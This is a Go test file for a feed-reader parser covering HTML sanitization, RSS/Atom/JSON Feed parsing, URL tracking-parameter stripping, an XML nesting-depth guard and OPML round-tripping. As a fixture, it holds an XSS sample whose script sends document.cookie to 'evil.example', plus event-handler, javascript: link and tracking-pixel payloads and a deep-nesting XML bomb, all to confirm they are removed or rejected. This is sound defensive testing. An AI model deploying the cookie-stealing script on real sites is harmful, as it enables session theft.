package parser

import (
	"strings"
	"testing"
)

func TestSanitizeHTMLBlocksScriptsAndTrackers(t *testing.T) {
	raw := `
		<p onclick="alert(1)">Hello <strong>World</strong></p>
		<script>fetch("https://evil.example/steal?c=" + document.cookie)</script>
		<iframe src="https://evil.example/frame"></iframe>
		<img src="https://tracker.example/pixel.gif?u=123" width="1" height="1" onerror="alert(2)" />
		<a href="javascript:alert(3)">Bad Link</a>
		<a href="https://docs.example.org/guide?a=1" onclick="evil()">Good Link</a>
	`
	cleanHTML, plain := SanitizeHTML(raw, 400)

	forbidden := []string{"<script", "alert(", "<iframe", "<img", "tracker.example", "javascript:", "onclick", "onerror"}
	for _, f := range forbidden {
		if strings.Contains(strings.ToLower(cleanHTML), strings.ToLower(f)) {
			t.Errorf("sanitized HTML unexpectedly contains %q: %s", f, cleanHTML)
		}
	}
	if !strings.Contains(cleanHTML, `href="https://docs.example.org/guide?a=1"`) {
		t.Errorf("expected safe https link to be preserved: %s", cleanHTML)
	}
	if !strings.Contains(cleanHTML, `rel="noopener noreferrer nofollow"`) {
		t.Errorf("expected safe link rel attribute: %s", cleanHTML)
	}
	if !strings.Contains(plain, "Hello World") || strings.Contains(plain, "document.cookie") {
		t.Errorf("unexpected plain summary: %q", plain)
	}
}

func TestParseRSSAtomJSONAndDepthLimit(t *testing.T) {
	rss := `<?xml version="1.0" encoding="UTF-8"?>
	<rss version="2.0"><channel><title>Tech Weekly</title><link>https://tech.example.org/</link>
	<item><title>Go 1.25 Released</title><guid>go-125</guid>
	<link>https://tech.example.org/go-125?utm_source=rss&amp;fbclid=xyz#top</link>
	<description><![CDATA[<p>Fast builds</p><img src="https://px.example/1x1.gif"/>]]></description>
	<pubDate>Mon, 29 Dec 2026 08:00:00 +0000</pubDate></item></channel></rss>`

	feed, err := ParseFeed([]byte(rss), "en")
	if err != nil {
		t.Fatalf("ParseFeed RSS error: %v", err)
	}
	if feed.FeedType != "rss" || len(feed.Items) != 1 {
		t.Fatalf("unexpected RSS parse result: %+v", feed)
	}
	if feed.Items[0].CanonicalURL != "https://tech.example.org/go-125" {
		t.Errorf("tracking params not stripped: %s", feed.Items[0].CanonicalURL)
	}
	if strings.Contains(feed.Items[0].SanitizedHTML, "<img") {
		t.Errorf("tracking pixel img not stripped")
	}

	atom := `<?xml version="1.0" encoding="utf-8"?>
	<feed xmlns="http://www.w3.org/2005/Atom"><title>Atom Radar</title>
	<entry><id>atom-1</id><title>Kubernetes Update</title>
	<link rel="alternate" href="https://k8s.example.org/1.33"/>
	<summary>Native sidecar GA</summary><updated>2026-12-29T09:00:00Z</updated></entry></feed>`
	af, err := ParseFeed([]byte(atom), "en")
	if err != nil || af.FeedType != "atom" || len(af.Items) != 1 {
		t.Fatalf("ParseFeed Atom failed: %v, %+v", err, af)
	}

	jfBytes := `{"version":"https://jsonfeed.org/version/1.1","title":"JSON Feed","home_page_url":"https://jf.example.org","items":[{"id":"jf-1","url":"https://jf.example.org/p1","title":"AI Inference","content_html":"<p>Disaggregated serving</p><script>x()</script>","date_published":"2026-12-29T10:00:00Z"}]}`
	jf, err := ParseFeed([]byte(jfBytes), "en")
	if err != nil || jf.FeedType != "json" || len(jf.Items) != 1 {
		t.Fatalf("ParseFeed JSON failed: %v, %+v", err, jf)
	}
	if strings.Contains(jf.Items[0].SanitizedHTML, "<script") {
		t.Fatalf("script leaked in JSON feed")
	}

	// Deep XML nesting bomb
	deep := strings.Repeat("<a>", MaxXMLDepth+5) + "x" + strings.Repeat("</a>", MaxXMLDepth+5)
	if _, err := ParseFeed([]byte(deep), "en"); err == nil {
		t.Fatalf("expected deep XML to fail depth guard")
	}
}

func TestOPMLRoundTrip(t *testing.T) {
	feeds := []OPMLFeed{
		{Title: "Cloud Weekly", FeedURL: "https://cloud.example.org/rss.xml", SiteURL: "https://cloud.example.org", Folder: "Cloud"},
		{Title: "CVE Watch", FeedURL: "https://sec.example.org/atom.xml", SiteURL: "https://sec.example.org", Folder: "Security"},
	}
	xmlBytes, err := BuildOPML("Test OPML", feeds)
	if err != nil {
		t.Fatalf("BuildOPML error: %v", err)
	}
	parsed, err := ParseOPML(xmlBytes)
	if err != nil {
		t.Fatalf("ParseOPML error: %v", err)
	}
	if len(parsed) != 2 || parsed[0].Folder != "Cloud" || parsed[1].Folder != "Security" {
		t.Fatalf("unexpected OPML roundtrip: %+v", parsed)
	}
}
